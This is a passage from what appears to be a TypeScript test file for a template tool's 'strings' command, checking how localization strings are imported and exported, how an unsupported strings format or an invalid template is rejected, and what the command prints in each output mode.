    const { text: _omitted, ...copy } = entry;
    const strings = join(dir, "strings.json");
    write(strings, {
      ...data,
      strings: [{ ...entry, text: `Hallo ${tag} Sable` }, copy],
    });
    expect(runStrings(parseArgs(["strings", "import", file, strings]))).toBe(0);
    expect(stdout.join("")).toBe(
      `Applied 1 strings to ${file}\n  Skipped missing/content: missing\n`,
    );
    expect(read(file).blocks[0].l10n.de.text.content.value).toBe(
      "Hallo {{name}} Sable",
    );
  });

  it("applies the last entry when a strings file lists a field twice", () => {
    const data = exported();
    const entry = data.strings.find((s) => s.id === "missing/content")!;
    const tag = '<x id="1"/>';
    const strings = join(dir, "strings.json");
    write(strings, {
      ...data,
      strings: [
        { ...entry, text: `Hallo ${tag} erst` },
        { ...entry, text: `Hallo ${tag} Sable` },
      ],
    });
    expect(runStrings(parseArgs(["strings", "import", file, strings]))).toBe(0);
    expect(stdout.join("")).toBe(`Applied 1 strings to ${file}\n`);
    expect(read(file).blocks[0].l10n.de.text.content.value).toBe(
      "Hallo {{name}} Sable",
    );
  });

  it("rejects a strings file that is not strings/1", () => {
    const strings = join(dir, "strings.json");
    write(strings, { templatical: "strings/2" });
    expect(() =>
      runStrings(parseArgs(["strings", "import", file, strings, "--cwd", dir])),
    ).toThrow(
      new InputError(
        `${strings} must be a strings/1 file with sourceLocale, targetLocale and LocaleString entries.`,
      ),
    );
    expect(read(file).blocks[0].l10n).toBeUndefined();
  });

  it("rejects a template that is not structurally valid and lists each issue message", () => {
    write(file, { blocks: [], settings: "nope" });
    let caught: unknown;
    try {
      runStrings(
        parseArgs(["strings", "export", file, "--locale", "de", "--cwd", dir]),
      );
    } catch (error) {
      caught = error;
    }
    expect(caught).toBeInstanceOf(InvalidTemplateError);
    expect((caught as InvalidTemplateError).message).toBe(
      `${file} is not structurally valid.`,
    );
    expect((caught as InvalidTemplateError).errors).toEqual([
      "settings must be an object",
    ]);
  });

  it("prints the strings file in human mode and a count when --out is a path", () => {
    setJsonMode(false);
    const expected = exported();
    stdout.length = 0;
    expect(
      runStrings(
        parseArgs(["strings", "export", file, "--locale", "de", "--cwd", dir]),
      ),
    ).toBe(0);
    expect(JSON.parse(stdout.join(""))).toEqual(expected);

    stdout.length = 0;
    const out = join(dir, "nested", "de.json");
    expect(
      runStrings(
        parseArgs([
          "strings",
          "export",
          file,
          "--locale",
          "de",
          "--out",
          out,
          "--cwd",
          dir,
        ]),
      ),
    ).toBe(0);
    expect(stdout.join("")).toBe(
      `Exported ${expected.strings.length} strings to ${out}\n`,
    );
    expect(JSON.parse(readFileSync(out, "utf8"))).toEqual(expected);
  });
});
